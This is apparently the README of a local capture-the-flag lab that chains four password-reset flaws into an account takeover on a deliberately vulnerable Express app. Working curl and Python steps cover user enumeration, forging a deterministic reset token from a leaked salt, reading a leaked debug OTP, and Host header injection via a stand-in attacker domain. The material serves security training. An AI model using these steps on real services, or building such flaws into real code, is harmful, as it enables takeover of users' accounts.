# ResetMe — Boss App #3

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Port:** 8998

---

## Scenario

ResetMe is Vantage Corp's account-recovery service. You're doing a black-box
assessment of the "forgot password" flow — no credentials, no support-desk
help. The target is a "protected" high-value account, `rwhitfield`, which has
extra OTP and email-confirmation steps bolted onto the normal reset flow.

Your objective: **full takeover of `rwhitfield`**, entirely through the
recovery flow. There are **4 distinct vulnerabilities** to chain — skip any
one and the protected account's extra steps hold.

---

## Starting Point

```bash
chmod +x run.sh
./run.sh   # port 8998
```

Visit: `http://localhost:8998`

Watch the server console throughout — it stands in for the real email/SMS
inbox, same as the standalone password-reset labs.

---

## Tools to Use

- **Burp Suite** (Proxy + Repeater) — to inspect and replay each step, and to
  set the spoofed `Host` header in Stage 4
- **curl** / **python3** — every stage below is fully scriptable
- **A hash calculator** (or just `hashlib` in Python) — for Stage 2

---

## Attack Stages

Work through these in order.

### Stage 1 — Recon (User Enumeration)

**Objective:** Confirm `rwhitfield` is a real account.

```bash
curl -s -X POST http://localhost:8998/forgot-password -d "username=rwhitfield"
curl -s -X POST http://localhost:8998/forgot-password -d "username=totally-made-up-name"
```

Compare the two responses — one confirms the account exists, the other
doesn't. No flag here; this is pure recon.

---

### Stage 2 — Predictable Reset Token

Reset tokens are generated as `sha256(username + ":" + SALT)`, truncated to
32 hex chars — fully deterministic, no per-request randomness. The salt,
`vantage-2024-reset-salt`, was found hardcoded in a Vantage Corp public
GitHub commit — a real, common leak pattern.

**Objective:** Compute the token for `rwhitfield` offline and get it accepted.

```bash
python3 -c "
import hashlib
token = hashlib.sha256(b'rwhitfield:vantage-2024-reset-salt').hexdigest()[:32]
print(token)
"
```

```bash
curl -s -X POST http://localhost:8998/verify-reset-token \
  -d "username=rwhitfield&token=<computed token>"
```

**Flag (Stage 2):** `RM{predictable_reset_token_stage2}`
Returned in the JSON — along with the news that this account also needs an
OTP.

---

### Stage 3 — OTP Resend Abuse

The protected account requires a 4-digit OTP (texted to the real
`rwhitfield`) in addition to the token. You don't have their phone — but the
"resend code" endpoint has a leftover QA debug field that echoes the code
straight back in its own response.

**Objective:** Get the current OTP without ever touching a real phone.

```bash
curl -s -X POST http://localhost:8998/resend-otp -d "username=rwhitfield"
```

**Flag (Stage 3):** `RM{otp_resend_leak_stage3}`
Also returned in that response, alongside `_debug_otp` — the code you need
for the next step.

---

### Stage 4 — Host Header Injection → Full Takeover

Token and OTP both check out, but this is a protected account — the actual
password change doesn't apply immediately. Instead, a confirmation link is
emailed out, and that link is built from the raw `Host` header of your
`/reset-password` request, with no validation at all.

**Objective:** Poison the `Host` header so the confirmation link (and its
token) prints to the console pointing at a domain you control — then use
that token to finalize the takeover.

```bash
curl -s -X POST http://localhost:8998/reset-password \
  -H "Host: attacker-controlled-domain.evil" \
  -d "username=rwhitfield&token=<token from stage 2>&otp=<otp from stage 3>&newPassword=PwnedByAttacker123!"
```

Check the server console — the confirmation link now points at
`attacker-controlled-domain.evil`, with a fresh confirm token attached (in
reality, that domain is the attacker's, so they receive the click/request
directly instead of the real Vantage Corp domain).

```bash
curl -s "http://localhost:8998/confirm-reset?token=<confirm token from the console>"
```

**FINAL FLAG:** `RM{host_header_hijacked_confirm_full_takeover_final}`
`rwhitfield`'s password is now the one you chose.

---

## Chain Summary

```
[Recon]           User enumeration → confirm rwhitfield exists
    ↓
[Token]           Predictable reset token (sha256 of username + leaked salt) → accepted
    ↓
[2FA Bypass]      OTP resend endpoint leaks the code in its own response
    ↓
[Hijack]          Host header injection → confirmation link (and its token) sent to an attacker-controlled domain
    ↓
[Owned]           Confirm the change yourself → full account takeover
```

---

## What's Actually Vulnerable

| Bug | Location | Class |
|-----|----------|-------|
| User enumeration | `POST /forgot-password` — distinct message for valid vs. invalid username | OWASP A07 |
| Predictable reset token | `predictableToken()` — deterministic hash, no randomness, static leaked salt | OWASP A02 |
| OTP resend abuse | `POST /resend-otp` — echoes the fresh code back via `_debug_otp` | OWASP A02 |
| Host header injection | `POST /reset-password` — confirmation link built from raw `req.headers.host` | OWASP A05 |

---

## Progress Check

```bash
curl -s http://localhost:8998/api/chain-status
```

Returns where you are in the chain and a hint for the next step.
